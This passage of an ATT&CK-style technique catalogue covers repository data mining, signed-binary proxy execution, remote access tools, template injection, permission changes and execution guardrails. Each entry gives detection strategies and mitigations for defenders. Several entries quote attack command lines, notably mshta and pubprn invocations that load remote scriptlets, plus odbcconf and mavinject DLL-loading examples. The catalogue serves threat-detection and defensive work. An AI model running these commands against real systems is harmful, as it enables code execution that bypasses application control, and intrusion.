Tactics: collection. Platforms: Linux, Windows, macOS, SaaS, IaaS, Office Suite.
Adversaries may leverage information repositories to mine valuable information. Information repositories are tools that allow for storage of information, typically to facilitate collaboration or information sharing between users, and can store a wide variety of data that may aid adversaries in further objectives, such as Credential Access, Lateral Movement, or Defense Evasion, or direct access to the target information. Adversaries may also abuse external sharing features to share sensitive documents with recipients outside of the organization (i.e., Transfer Data to Cloud Account). The following is a brief list of example information that may hold potential value to an adversary and may als
Detection: Abuse of Information Repositories for Data Collection - Programmatic or excessive access to file shares, SharePoint, or database repositories by users not typically interacting with them. This includes abnormal access by privileged accounts, enumeration of large numbers of files, or downloads of
Mitigations: Multi-factor Authentication; Out-of-Band Communications Channel; User Training; Software Configuration; User Account Management
Used by: APT28, NIMBUS MANTICORE

### T1213.001 Confluence
Tactics: collection. Platforms: SaaS.
Adversaries may leverage Confluence repositories to mine valuable information. Often found in development environments alongside Atlassian JIRA, Confluence is generally used to store development-related documentation; however, it may contain more diverse categories of useful information, such as: * Policies, procedures, and standards * Physical / logical network diagrams * System architecture diagrams * Technical system documentation * Testing / development credentials (i.e., Unsecured Credentials) * Work / project schedules * Source code snippets * Links to network shares and other internal resources
Detection: Programmatic and Excessive Access to Confluence Documentation - Detection of excessive or programmatic access to Confluence spaces or pages, particularly by privileged users, through a combination of access logs, API usage, and identity context. Correlates logon sessions, user roles, and abnormal docume
Mitigations: User Training; Audit; User Account Management
Used by: LAPSUS$

### T1213.002 Sharepoint
Tactics: collection. Platforms: Office Suite, Windows.
Adversaries may leverage the SharePoint repository as a source to mine valuable information. SharePoint will often contain useful information for an adversary to learn about the structure and functionality of the internal network and systems. For example, the following is a list of example information that may hold potential value to an adversary and may also be found on SharePoint: * Policies, procedures, and standards * Physical / logical network diagrams * System architecture diagrams * Technical system documentation * Testing / development credentials (i.e., Unsecured Credentials) * Work / project schedules * Source code snippets * Links to network shares and other internal resources
Detection: Detecting Abnormal SharePoint Data Mining by Privileged or Rare Users - Privileged or rarely used accounts performing bulk access to SharePoint files or metadata over a short time window, indicating potential scripted collection of sensitive internal documents.
Mitigations: Audit; User Account Management; User Training
Used by: APT28, Akira, Chimera, HAFNIUM, Ke3chang, LAPSUS$

### T1213.003 Code Repositories
Tactics: collection. Platforms: SaaS.
Adversaries may leverage code repositories to collect valuable information. Code repositories are tools/services that store source code and automate software builds. They may be hosted internally or privately on third party sites such as Github, GitLab, SourceForge, and BitBucket. Users typically interact with code repositories through a web application or command-line utilities such as git. Once adversaries gain access to a victim network or a private code repository, they may collect sensitive information such as proprietary source code or Unsecured Credentials contained within software's source code. Having access to software's source code may allow adversaries to develop Exploits, while 
Detection: Detecting Bulk or Anomalous Access to Private Code Repositories via SaaS Platforms - Anomalous or bulk download activity from private or restricted repositories by non-developer or privileged accounts, often preceded by unusual login behavior (e.g., unfamiliar geo, OAuth token use, elevated API rate).
Mitigations: User Training; Audit; User Account Management; Multi-factor Authentication
Used by: APT41, LAPSUS$, Scattered Spider, ShinyHunters

### T1213.004 Customer Relationship Management Software
Tactics: collection. Platforms: SaaS.
Adversaries may leverage Customer Relationship Management (CRM) software to mine valuable information. CRM software is used to assist organizations in tracking and managing customer interactions, as well as storing customer data. Once adversaries gain access to a victim organization, they may mine CRM software for customer data. This may include personally identifiable information (PII) such as full names, emails, phone numbers, and addresses, as well as additional details such as purchase histories and IT support interactions. By collecting this data, an adversary may be able to send personalized Phishing emails, engage in SIM swapping, or otherwise target the organization’s customers in wa
Detection: Detecting Suspicious Access to CRM Data in SaaS Environments - Anomalous high-volume access to customer records in CRM software by a non-CRM admin user account, especially following initial authentication from a rare location or device. Behavior includes abnormal access to PII fields or data exports wi
Mitigations: User Account Management; User Training; Software Configuration; Audit

### T1213.005 Messaging Applications
Tactics: collection. Platforms: Office Suite, SaaS.
Adversaries may leverage chat and messaging applications, such as Microsoft Teams, Google Chat, and Slack, to mine valuable information. The following is a brief list of example information that may hold potential value to an adversary and may also be found on messaging applications: * Testing / development credentials (i.e., Chat Messages) * Source code snippets * Links to network shares and other internal resources * Proprietary data * Discussions about ongoing incident response efforts In addition to exfiltrating data from messaging applications, adversaries may leverage data from chat messages in order to improve their targeting - for example, by learning more about an environment or eva
Detection: Detecting Unauthorized Collection from Messaging Applications in SaaS and Office Environments - Atypical access to Slack or Teams conversations via APIs, automation tokens, or bulk message export functionality, particularly after an account takeover or rare sign-in pattern. Often includes mass retrieval of chat history, download of me
Mitigations: User Training; Audit; Out-of-Band Communications Channel
Used by: APT38, Fox Kitten, LAPSUS$, NIMBUS MANTICORE, Scattered Spider

### T1213.006 Databases
Tactics: collection. Platforms: IaaS, Linux, macOS, SaaS, Windows.
Adversaries may leverage databases to mine valuable information. These databases may be hosted on-premises or in the cloud (both in platform-as-a-service and software-as-a-service environments). Examples of databases from which information may be collected include MySQL, PostgreSQL, MongoDB, Amazon Relational Database Service, Azure SQL Database, Google Firebase, and Snowflake. Databases may include a variety of information of interest to adversaries, such as usernames, hashed passwords, personally identifiable information, and financial data. Data collected from databases may be used for Lateral Movement, Command and Control, or Exfiltration. Data exfiltrated from databases may also be used
Detection: Suspicious Database Access and Dump Activity Across Environments (T1213.006) - Unusual database command-line access (e.g., `psql`, `mysql`, `mongo`) from non-admin users, occurring outside typical automation windows or without known service context. Often followed by data dumps to .sql/.csv files or outbound data tran
Mitigations: User Training; Encrypt Sensitive Information; Software Configuration; User Account Management; Audit
Used by: APT38, FIN6, Sandworm Team, Sea Turtle, ShinyHunters, Turla

### T1216 System Script Proxy Execution
Tactics: stealth. Platforms: Windows.
Adversaries may use trusted scripts, often signed with certificates, to proxy the execution of malicious files. Several Microsoft signed scripts that have been downloaded from Microsoft or are default on Windows installations can be used to proxy execution of other files. This behavior may be abused by adversaries to execute malicious files that could bypass application control and signature validation on systems.
Detection: Detection of Script-Based Proxy Execution via Signed Microsoft Utilities - Execution of Microsoft-signed scripts (e.g., pubprn.vbs, installutil.exe, wscript.exe, cscript.exe) used to proxy execution of untrusted or external binaries. Behavior is detected through command-line process lineage, child process spawning
Mitigations: Execution Prevention

### T1216.001 PubPrn
Tactics: stealth. Platforms: Windows.
Adversaries may use PubPrn to proxy execution of malicious remote files. PubPrn.vbs is a Visual Basic script that publishes a printer to Active Directory Domain Services. The script may be signed by Microsoft and is commonly executed through the Windows Command Shell via `Cscript.exe`. For example, the following code publishes a printer within the specified domain: `cscript pubprn Printer1 LDAP://CN=Container1,DC=Domain1,DC=Com`. Adversaries may abuse PubPrn to execute malicious payloads hosted on remote sites. To do so, adversaries may set the second `script:` parameter to reference a scriptlet file (.sct) hosted on a remote site. An example command is `pubprn.vbs 127.0.0.1 script:https://m
Detection: Detecting Remote Script Proxy Execution via PubPrn.vbs - Execution of PubPrn.vbs via cscript.exe using the 'script:' moniker to load and execute a remote .sct scriptlet file, bypassing signature validation and proxying remote payloads through a signed Microsoft script host.
Mitigations: Execution Prevention; Behavior Prevention on Endpoint
Used by: APT32

### T1216.002 SyncAppvPublishingServer
Tactics: stealth. Platforms: Windows.
Adversaries may abuse SyncAppvPublishingServer.vbs to proxy execution of malicious PowerShell commands. SyncAppvPublishingServer.vbs is a Visual Basic script associated with how Windows virtualizes applications (Microsoft Application Virtualization, or App-V). For example, Windows may render Win32 applications to users as virtual applications, allowing users to launch and interact with them as if they were installed locally. The SyncAppvPublishingServer.vbs script is legitimate, may be signed by Microsoft, and is commonly executed from `\System32` through the command line via `wscript.exe`. Adversaries may abuse SyncAppvPublishingServer.vbs to bypass PowerShell execution restrictions and eva
Detection: Detecting PowerShell Execution via SyncAppvPublishingServer.vbs Proxy Abuse - Execution of SyncAppvPublishingServer.vbs through wscript.exe with a command-line containing embedded PowerShell, proxying malicious PowerShell execution through a Microsoft-signed VBScript interpreter to evade detection and restrictions.
Mitigations: Execution Prevention

### T1217 Browser Information Discovery
Tactics: discovery. Platforms: Linux, macOS, Windows.
Adversaries may enumerate information about browsers to learn more about compromised environments. Data saved by browsers (such as bookmarks, accounts, and browsing history) may reveal a variety of personal information about users (e.g., banking sites, relationships/interests, social media, etc.) as well as details about internal network resources such as servers, tools/dashboards, or other related infrastructure. Browser information may also highlight additional targets after an adversary has access to valid credentials, especially Credentials In Files associated with logins cached by a browser. Specific storage locations vary based on platform and/or application, but browser information is
Detection: Detection of Local Browser Artifact Access for Reconnaissance - Access to browser artifact locations (e.g., Chrome, Edge, Firefox) by processes like PowerShell, cmd.exe, or unknown tools, followed by file reads, decoding, or export operations indicating enumeration of bookmarks, autofill, or history dat
Used by: APT38, Chimera, Fox Kitten, Kimsuky, Moonstone Sleet, Scattered Spider

### T1218 System Binary Proxy Execution
Tactics: stealth. Platforms: Linux, macOS, Windows.
Adversaries may bypass process and/or signature-based defenses by proxying execution of malicious content with signed, or otherwise trusted, binaries. Binaries used in this technique are often Microsoft-signed files, indicating that they have been either downloaded from Microsoft or are already native in the operating system. Binaries signed with trusted digital certificates can typically execute on Windows systems protected by digital signature validation. Several Microsoft signed binaries that are default on Windows installations can be used to proxy execution of other files or commands. Similarly, on Linux systems adversaries may abuse trusted binaries such as `split` to proxy execution o
Detection: Detection of Proxy Execution via Trusted Signed Binaries Across Platforms - Execution of trusted, Microsoft-signed binaries such as `rundll32.exe`, `msiexec.exe`, or `regsvr32.exe` used to execute externally hosted, unsigned, or suspicious payloads through command-line parameters or network retrieval.
Mitigations: Exploit Protection; Filter Network Traffic; Privileged Account Management; Execution Prevention; Disable or Remove Feature or Program
Used by: Lazarus Group, Volt Typhoon

### T1218.001 Compiled HTML File
Tactics: stealth. Platforms: Windows.
Adversaries may abuse Compiled HTML files (.chm) to conceal malicious code. CHM files are commonly distributed as part of the Microsoft HTML Help system. CHM files are compressed compilations of various content such as HTML documents, images, and scripting/web related programming languages such as VBA, JScript, Java, and ActiveX. CHM content is displayed using underlying components of the Internet Explorer browser loaded by the HTML Help executable program (hh.exe). A custom CHM file containing embedded payloads could be delivered to a victim then triggered by User Execution. CHM execution may also bypass application control on older and/or unpatched systems that do not account for execution
Detection: Detection of Suspicious Compiled HTML File Execution via hh.exe - Execution of hh.exe to open a .chm file followed by suspicious child processes or script engine invocation (VBScript, JScript, mshta, powershell). Behavior includes loading a CHM file from untrusted locations, or immediately spawning comman
Mitigations: Restrict Web-Based Content; Execution Prevention
Used by: APT38, APT41, Dark Caracal, OilRig, Silence

### T1218.002 Control Panel
Tactics: stealth. Platforms: Windows.
Adversaries may abuse control.exe to proxy execution of malicious payloads. The Windows Control Panel process binary (control.exe) handles execution of Control Panel items, which are utilities that allow users to view and adjust computer settings. Control Panel items are registered executable (.exe) or Control Panel (.cpl) files; the latter are actually renamed dynamic-link library (.dll) files that export a `CPlApplet` function. For ease of use, Control Panel items typically include graphical menus available to users after being registered and loaded into the Control Panel. Control Panel items can be executed directly from the command line, programmatically via an application programming in
Detection: Detection of Malicious Control Panel Item Execution via control.exe or Rundll32 - Execution of control.exe or rundll32.exe with parameters pointing to CPL files, especially from non-standard directories or newly created files, followed by suspicious child process execution or registry modifications registering new Contro
Mitigations: Restrict File and Directory Permissions; Execution Prevention

### T1218.003 CMSTP
Tactics: stealth. Platforms: Windows.
Adversaries may abuse CMSTP to proxy execution of malicious code. The Microsoft Connection Manager Profile Installer (CMSTP.exe) is a command-line program used to install Connection Manager service profiles. CMSTP.exe accepts an installation information file (INF) as a parameter and installs a service profile leveraged for remote access connections. Adversaries may supply CMSTP.exe with INF files infected with malicious commands. Similar to Regsvr32 / ”Squiblydoo”, CMSTP.exe may be abused to load and execute DLLs and/or COM scriptlets (SCT) from remote servers. This execution may also bypass AppLocker and other application control defenses since CMSTP.exe is a legitimate binary that may be s
Detection: Detection of Malicious Profile Installation via CMSTP.exe - Execution of CMSTP.exe with arguments pointing to suspicious or remote INF/SCT/DLL payloads, optionally followed by outbound network connections to untrusted IPs, process injection via COM interfaces (CMSTPLUA, CMLUAUTIL), registry modifica
Mitigations: Execution Prevention; Disable or Remove Feature or Program
Used by: Cobalt Group, MuddyWater

### T1218.004 InstallUtil
Tactics: stealth. Platforms: Windows.
Adversaries may use InstallUtil to proxy execution of code through a trusted Windows utility. InstallUtil is a command-line utility that allows for installation and uninstallation of resources by executing specific installer components specified in .NET binaries. The InstallUtil binary may also be digitally signed by Microsoft and located in the .NET directories on a Windows system: `C:\Windows\Microsoft.NET\Framework\v<version>\InstallUtil.exe` and `C:\Windows\Microsoft.NET\Framework64\v<version>\InstallUtil.exe`. InstallUtil may also be used to bypass application control through use of attributes within the binary that execute the class decorated with the attribute `[System.ComponentModel.
Detection: Detection of Malicious Code Execution via InstallUtil.exe - Execution of InstallUtil.exe from .NET framework directories with arguments specifying non-standard or attacker-supplied assemblies, especially when followed by suspicious child process creation or script execution. Detection also includes 
Mitigations: Execution Prevention; Disable or Remove Feature or Program
Used by: Mustang Panda, menuPass

### T1218.005 Mshta
Tactics: stealth. Platforms: Windows.
Adversaries may abuse mshta.exe to proxy execution of malicious .hta files and Javascript or VBScript through a trusted Windows utility. There are several examples of different types of threats leveraging mshta.exe during initial compromise and for execution of code. Mshta.exe is a utility that executes Microsoft HTML Applications (HTA) files. HTAs are standalone applications that execute using the same models and technologies of Internet Explorer, but outside of the browser. Files may be executed by mshta.exe through an inline script: `mshta vbscript:Close(Execute("GetObject(""script:https[:]//webserver/payload[.]sct"")"))` They may also be executed directly from URLs: `mshta http[:]//webse
Detection: Detecting Mshta-based Proxy Execution via Suspicious HTA or Script Invocation - Detection of mshta.exe execution where command-line arguments reference remote or local HTA/script content (VBScript/JScript) followed by subsequent file creation, network retrieval, or process spawning that indicates payload execution outs
Mitigations: Execution Prevention; Disable or Remove Feature or Program
Used by: APT29, APT32, APT38, Confucius, Earth Lusca, FIN7

### T1218.007 Msiexec
Tactics: stealth. Platforms: Windows.
Adversaries may abuse msiexec.exe to proxy execution of malicious payloads. Msiexec.exe is the command-line utility for the Windows Installer and is thus commonly associated with executing installation packages (.msi). The Msiexec.exe binary may also be digitally signed by Microsoft. Adversaries may abuse msiexec.exe to launch local or network accessible MSI files. Msiexec.exe can also execute DLLs. Since it may be signed and native on Windows systems, msiexec.exe can be used to bypass application control solutions that do not account for its potential abuse. Msiexec.exe execution may also be elevated to SYSTEM privileges if the `AlwaysInstallElevated` policy is enabled.
Detection: Detection of Msiexec Abuse for Local, Network, and DLL Execution - Detection of msiexec.exe execution where command-line arguments reference remote MSI packages, UNC paths, HTTP/HTTPS URLs, or DLLs, correlated with subsequent module loads and/or network connections to previously unseen destinations. The be
Mitigations: Disable or Remove Feature or Program; Privileged Account Management
Used by: APT38, Machete, Molerats, Rancor, TA505, ZIRCONIUM

### T1218.008 Odbcconf
Tactics: stealth. Platforms: Windows.
Adversaries may abuse odbcconf.exe to proxy execution of malicious payloads. Odbcconf.exe is a Windows utility that allows you to configure Open Database Connectivity (ODBC) drivers and data source names. The Odbcconf.exe binary may be digitally signed by Microsoft. Adversaries may abuse odbcconf.exe to bypass application control solutions that do not account for its potential abuse. Similar to Regsvr32, odbcconf.exe has a `REGSVR` flag that can be misused to execute DLLs (ex: `odbcconf.exe /S /A &lbrace;REGSVR "C:\Users\Public\file.dll"&rbrace;`).
Detection: Detecting Odbcconf Proxy Execution of Malicious DLLs - Identifies abuse of odbcconf.exe to execute malicious DLLs using the REGSVR command flag. Behavior chain: (1) Process creation of odbcconf.exe with /REGSVR or /A {REGSVR ...} arguments → (2) DLL load by odbcconf.exe of non-standard or unsig
Mitigations: Disable or Remove Feature or Program; Execution Prevention
Used by: Cobalt Group

### T1218.009 Regsvcs/Regasm
Tactics: stealth. Platforms: Windows.
Adversaries may abuse Regsvcs and Regasm to proxy execution of code through a trusted Windows utility. Regsvcs and Regasm are Windows command-line utilities that are used to register .NET Component Object Model (COM) assemblies. Both are binaries that may be digitally signed by Microsoft. Both utilities may be used to bypass application control through use of attributes within the binary to specify code that should be run before registration or unregistration: `[ComRegisterFunction]` or `[ComUnregisterFunction]` respectively. The code with the registration and unregistration attributes will be executed even if the process is run under insufficient privileges and fails to execute.
Detection: Detecting .NET COM Registration Abuse via Regsvcs/Regasm - Abuse of Regsvcs.exe or Regasm.exe to execute arbitrary code embedded in .NET assemblies via [ComRegisterFunction]/[ComUnregisterFunction]. Behavioral chain: (1) Process creation of regsvcs/regasm with suspicious assembly paths/flags → (2) 
Mitigations: Execution Prevention; Disable or Remove Feature or Program

### T1218.010 Regsvr32
Tactics: stealth. Platforms: Windows.
Adversaries may abuse Regsvr32.exe to proxy execution of malicious code. Regsvr32.exe is a command-line program used to register and unregister object linking and embedding controls, including dynamic link libraries (DLLs), on Windows systems. The Regsvr32.exe binary may also be signed by Microsoft. Malicious usage of Regsvr32.exe may avoid triggering security tools that may not monitor execution of, and modules loaded by, the regsvr32.exe process because of allowlists or false positives from Windows using regsvr32.exe for normal operations. Regsvr32.exe can also be used to specifically bypass application control using functionality to load COM scriptlets to execute DLLs under user permissio
Detection: Detection Strategy for System Binary Proxy Execution: Regsvr32 - Detection focuses on identifying anomalous regsvr32.exe executions that deviate from normal administrative or system use. Defenders may observe regsvr32.exe loading scriptlets or DLLs from unusual paths (especially temporary directories or 
Mitigations: Exploit Protection
Used by: APT19, APT32, Blue Mockingbird, Cobalt Group, Deep Panda, Inception

### T1218.011 Rundll32
Tactics: stealth. Platforms: Windows.
Adversaries may abuse rundll32.exe to proxy execution of malicious code. Using rundll32.exe, vice executing directly (i.e. Shared Modules), may avoid triggering security tools that may not monitor execution of the rundll32.exe process because of allowlists or false positives from normal operations. Rundll32.exe is commonly associated with executing DLL payloads (ex: `rundll32.exe {DLLname, DLLfunction}`). Rundll32.exe can also be used to execute Control Panel Item files (.cpl) through the undocumented shell32.dll functions `Control_RunDLL` and `Control_RunDLLAsUser`. Double-clicking a .cpl file also causes rundll32.exe to execute. For example, ClickOnce can be proxied through Rundll32.exe. R
Detection: Detection Strategy for T1218.011 Rundll32 Abuse - Detects rundll32.exe invoked with atypical arguments (.dll, .cpl, javascript:, mshtml). DLLs not normally loaded by rundll32 are mapped into memory. Control_RunDLL or RunHTMLApplication invoked. Suspicious DLLs or scripts accessed from disk
Mitigations: Exploit Protection
Used by: APT19, APT28, APT3, APT32, APT38, APT41

### T1218.012 Verclsid
Tactics: stealth. Platforms: Windows.
Adversaries may abuse verclsid.exe to proxy execution of malicious code. Verclsid.exe is known as the Extension CLSID Verification Host and is responsible for verifying each shell extension before they are used by Windows Explorer or the Windows Shell. Adversaries may abuse verclsid.exe to execute malicious payloads. This may be achieved by running `verclsid.exe /S /C {CLSID}`, where the file is referenced by a Class ID (CLSID), a unique identification number used to identify COM objects. COM payloads executed by verclsid.exe may be able to perform various malicious actions, such as loading and executing COM scriptlets (SCT) from remote servers (similar to Regsvr32). Since the binary may be 
Detection: Detection Strategy for T1218.012 Verclsid Abuse - Detects abuse of verclsid.exe to execute COM objects by monitoring process creation, CLSID arguments, DLLs or scriptlet engines loaded into memory, and If the CLSID points to remote SCT/HTA content, verclsid.exe makes outbound connections.
Mitigations: Execution Prevention; Filter Network Traffic; Disable or Remove Feature or Program

### T1218.013 Mavinject
Tactics: stealth. Platforms: Windows.
Adversaries may abuse mavinject.exe to proxy execution of malicious code. Mavinject.exe is the Microsoft Application Virtualization Injector, a Windows utility that can inject code into external processes as part of Microsoft Application Virtualization (App-V). Adversaries may abuse mavinject.exe to inject malicious DLLs into running processes (i.e. Dynamic-link Library Injection), allowing for arbitrary code execution (ex. `C:\Windows\system32\mavinject.exe PID /INJECTRUNNING PATH_DLL`). Since mavinject.exe may be digitally signed by Microsoft, proxying execution via this method may evade detection by security products because the execution is masked under a legitimate process. In addition 
Detection: Detecting Code Injection via mavinject.exe (App-V Injector) - Abuse of mavinject.exe to inject DLLs or import descriptors into another running process. Chain: (1) mavinject.exe starts with /INJECTRUNNING or /HMODULE → (2) mavinject obtains high-access handles to a target process (VM_WRITE/CREATE_THREA
Mitigations: Disable or Remove Feature or Program; Execution Prevention

### T1218.014 MMC
Tactics: stealth. Platforms: Windows.
Adversaries may abuse mmc.exe to proxy execution of malicious .msc files. Microsoft Management Console (MMC) is a binary that may be signed by Microsoft and is used in several ways in either its GUI or in a command prompt. MMC can be used to create, open, and save custom consoles that contain administrative tools created by Microsoft, called snap-ins. These snap-ins may be used to manage Windows systems locally or remotely. MMC can also be used to open Microsoft created .msc files to manage system configuration. For example, `mmc C:\Users\foo\admintools.msc /a` will open a custom, saved console msc file in author mode. Another common example is `mmc gpedit.msc`, which will open the Group Pol
Detection: Detecting MMC (.msc) Proxy Execution and Malicious COM Activation - Abuse of mmc.exe to execute non-Microsoft or user-staged .msc files and malicious COM CLSIDs. Behavioral chain: (1) suspicious mmc.exe invocation with /a or -Embedding and non-standard .msc path → (2) COM activation of non-baseline CLSIDs b
Mitigations: Disable or Remove Feature or Program; Execution Prevention
Used by: Medusa Group

### T1218.015 Electron Applications
Tactics: stealth. Platforms: Linux, macOS, Windows.
Adversaries may abuse components of the Electron framework to execute malicious code. The Electron framework hosts many common applications such as Signal, Slack, and Microsoft Teams. Originally developed by GitHub, Electron is a cross-platform desktop application development framework that employs web technologies like JavaScript, HTML, and CSS. The Chromium engine is used to display web content and Node.js runs the backend code. Due to the functional mechanics of Electron (such as allowing apps to run arbitrary commands), adversaries may also be able to perform malicious functions in the background potentially disguised as legitimate tools within the framework. For example, the abuse of `t
Detection: Detecting Electron Application Abuse for Proxy Execution - Abuse of trusted Electron apps (Teams, Slack, Chrome) to spawn child processes or execute payloads via malicious command-line arguments (e.g., --gpu-launcher) and modified app resources (.asar). Behavior chain: suspicious parent process (El
Mitigations: Exploit Protection; Disable or Remove Feature or Program; Execution Prevention

### T1219 Remote Access Tools
Tactics: command-and-control. Platforms: Linux, macOS, Windows.
An adversary may use legitimate remote access tools to establish an interactive command and control channel within a network. Remote access tools create a session between two trusted hosts through a graphical interface, a command line interaction, a protocol tunnel via development or management software, or hardware-level access such as KVM (Keyboard, Video, Mouse) over IP solutions. Desktop support software (usually graphical interface) and remote management software (typically command line interface) allow a user to control a computer remotely as if they are a local user inheriting the user or software permissions. This software is commonly used for troubleshooting, software installation, 
Detection: Behavior-Chain Detection for Remote Access Tools (Tool-Agnostic) - Chain of remote access tool behavior: (1) initial execution of remote-control/assist agent or GUI under user context; (2) persistence via service or autorun; (3) long-lived outbound connection/tunnel to external infrastructure; (4) interact
Mitigations: Execution Prevention; Filter Network Traffic; Limit Hardware Installation; Network Intrusion Prevention; Disable or Remove Feature or Program
Used by: Akira, BlackByte, Carbanak, Cobalt Group, DarkVishnya, FIN7

### T1219.001 IDE Tunneling
Tactics: command-and-control. Platforms: Linux, macOS, Windows.
Adversaries may abuse Integrated Development Environment (IDE) software with remote development features to establish an interactive command and control channel on target systems within a network. IDE tunneling combines SSH, port forwarding, file sharing, and debugging into a single secure connection, letting developers work on remote systems as if they were local. Unlike SSH and port forwarding, IDE tunneling encapsulates an entire session and may use proprietary tunneling protocols alongside SSH, allowing adversaries to blend in with legitimate development workflows. Some IDEs, like Visual Studio Code, also provide CLI tools (e.g., `code tunnel`) that adversaries may use to programmaticall
Detection: IDE Tunneling Detection via Process, File, and Network Behaviors - Detection of the creation of VSCode or JetBrains CLI tunneling profiles followed by persistent remote access via IDE-integrated tunnels, potentially authenticated via GitHub or JetBrains accounts.
Mitigations: Execution Prevention
Used by: Mustang Panda

### T1219.002 Remote Desktop Software
Tactics: command-and-control. Platforms: Linux, macOS, Windows.
An adversary may use legitimate desktop support software to establish an interactive command and control channel to target systems within networks. Desktop support software provides a graphical interface for remotely controlling another computer, transmitting the display output, keyboard input, and mouse control between devices using various protocols. Desktop support software tools, such as `VNC`, `Team Viewer`, `AnyDesk`, `ScreenConnect`, `LogMein`, `AmmyyAdmin`, and other remote monitoring and management (RMM) tools, are commonly used as legitimate technical support software and may be allowed by application control within a target environment. Remote access modules/features may also exis
Detection: Remote Desktop Software Execution and Beaconing Detection - Adversary installation or use of RMM software (e.g., TeamViewer, AnyDesk, ScreenConnect) followed by outbound beaconing or remote session establishment
Mitigations: Disable or Remove Feature or Program; Filter Network Traffic; Execution Prevention
Used by: Contagious Interview, Evilnum, Kimsuky, MuddyWater, Mustang Panda, RTM

### T1219.003 Remote Access Hardware
Tactics: command-and-control. Platforms: Linux, macOS, Windows.
An adversary may use legitimate remote access hardware to establish an interactive command and control channel to target systems within networks. These services, including IP-based keyboard, video, or mouse (KVM) devices such as TinyPilot and PiKVM, are commonly used as legitimate tools and may be allowed by peripheral device policies within a target environment. Remote access hardware may be physically installed and used post-compromise as an alternate communications channel for redundant access or as a way to establish an interactive remote session with the target system. Using hardware-based remote access tools may allow threat actors to bypass software security solutions and gain more co
Detection: Detect Remote Access via USB Hardware (TinyPilot, PiKVM) - Detection of USB-based remote access hardware (e.g., TinyPilot, PiKVM) attached to the host via drive or peripheral enumeration, triggering vendor identifiers or unusual EDID announcements.
Mitigations: Limit Hardware Installation

### T1220 XSL Script Processing
Tactics: stealth. Platforms: Windows.
Adversaries may bypass application control and obscure execution of code by embedding scripts inside XSL files. Extensible Stylesheet Language (XSL) files are commonly used to describe the processing and rendering of data within XML files. To support complex operations, the XSL standard includes support for embedded scripting in various languages. Adversaries may abuse this functionality to execute arbitrary files while potentially bypassing application control. Similar to Trusted Developer Utilities Proxy Execution, the Microsoft common line transformation utility binary (msxsl.exe) can be installed and used to execute malicious JavaScript embedded within local or remote (URL referenced) XS
Detection: Detect XSL Script Abuse via msxsl and wmic - Execution of XSL scripts via msxsl.exe or wmic.exe using embedded JScript or VBScript for proxy execution. Detection correlates process creation, command-line patterns, and module load behavior of scripting components (e.g., jscript.dll).
Mitigations: Execution Prevention
Used by: Cobalt Group, Higaisa

### T1221 Template Injection
Tactics: stealth. Platforms: Windows.
Adversaries may create or modify references in user document templates to conceal malicious code or force authentication attempts. For example, Microsoft’s Office Open XML (OOXML) specification defines an XML-based format for Office documents (.docx, xlsx, .pptx) to replace older binary formats (.doc, .xls, .ppt). OOXML files are packed together ZIP archives compromised of various XML files, referred to as parts, containing properties that collectively define how a document is rendered. Properties within parts may reference shared public resources accessed via online URLs. For example, template properties may reference a file, serving as a pre-formatted document blueprint, that is fetched wh
Detection: Template Injection Detection - Windows - Detection of Office or document viewer processes (e.g., winword.exe) initiating network connections to remote templates or executing scripts due to manipulated template references (e.g., embedded in .docx, .rtf, or .dotm files), followed by
Mitigations: Antivirus/Antimalware; Network Intrusion Prevention; User Training; Disable or Remove Feature or Program
Used by: APT28, Confucius, DarkHydrus, Dragonfly, Gamaredon Group, Inception

### T1222 File and Directory Permissions Modification
Tactics: defense-impairment. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may modify file or directory permissions/attributes to evade access control lists (ACLs) and access protected files. File and directory permissions are commonly managed by ACLs configured by the file or directory owner, or users with the appropriate permissions. File and directory ACL implementations vary by platform, but generally explicitly designate which users or groups can perform which actions (read, write, execute, etc.). Modifications may include changing specific access rights, which may require taking ownership of a file or directory and/or elevated permissions depending on the file or directory’s existing permissions. This may enable malicious activity such as modifyin
Detection: Multi-Platform File and Directory Permissions Modification Detection Strategy - Sequential behavioral chain of privilege escalation through permission modification: (1) Process creation of permission-modifying utilities (icacls, takeown, attrib, cacls), (2) Correlation with unusual user context or timing, (3) DACL modi
Mitigations: Restrict File and Directory Permissions; Privileged Account Management

### T1222.001 Windows Permissions
Tactics: defense-impairment. Platforms: Windows.
Adversaries may modify file or directory permissions/attributes to evade access control lists (ACLs) and access protected files. File and directory permissions are commonly managed by ACLs configured by the file or directory owner, or users with the appropriate permissions. File and directory ACL implementations vary by platform, but generally explicitly designate which users or groups can perform which actions (read, write, execute, etc.). Windows implements file and directory ACLs as Discretionary Access Control Lists (DACLs). Similar to a standard ACL, DACLs identify the accounts that are allowed or denied access to a securable object. When an attempt is made to access a securable object,
Detection: Windows DACL Manipulation Behavioral Chain Detection Strategy - Multi-stage Windows DACL manipulation behavioral chain: (1) Process creation of permission-modifying utilities (icacls.exe, takeown.exe, attrib.exe, cacls.exe) or PowerShell ACL cmdlets, (2) Command-line analysis revealing privilege escalat
Mitigations: Privileged Account Management; Restrict File and Directory Permissions
Used by: Storm-1811, Wizard Spider

### T1222.002 Linux and Mac Permissions
Tactics: defense-impairment. Platforms: Linux, macOS.
Adversaries may modify file or directory permissions/attributes to evade access control lists (ACLs) and access protected files. File and directory permissions are commonly managed by ACLs configured by the file or directory owner, or users with the appropriate permissions. File and directory ACL implementations vary by platform, but generally explicitly designate which users or groups can perform which actions (read, write, execute, etc.). Most Linux and Linux-based platforms provide a standard set of permission groups (user, group, and other) and a standard set of permissions (read, write, and execute) that are applied to each group. While nuances of each platform’s permissions implementat
Detection: Unix-like File Permission Manipulation Behavioral Chain Detection Strategy - Linux permission escalation behavioral chain: (1) Process creation of permission modification utilities (chmod, chown, chgrp, setfacl) with suspicious parameters indicating privilege escalation intent, (2) System call analysis revealing dir
Mitigations: Restrict File and Directory Permissions; Privileged Account Management
Used by: APT32, APT38, Rocke, TeamTNT

### T1480 Execution Guardrails
Tactics: stealth. Platforms: ESXi, Linux, macOS, Windows.
Adversaries may use execution guardrails to constrain execution or actions based on adversary supplied and environment specific conditions that are expected to be present on the target. Guardrails ensure that a payload only executes against an intended target and reduces collateral damage from an adversary’s campaign. Values an adversary can provide about a target system or environment to use as guardrails may include specific network share names, attached physical devices, files, joined Active Directory (AD) domains, and local/external IP addresses. Guardrails can be used to prevent exposure of capabilities in environments that are not intended to be compromised or operated within. This use
Detection: Multi-Platform Execution Guardrails Environmental Validation Detection Strategy - Windows environmental validation behavioral chain: (1) Rapid system discovery reconnaissance through WMI queries, registry enumeration, and network share discovery, (2) Environment-specific artifact collection (hostname, domain, IP addresse
Mitigations: Do Not Mitigate
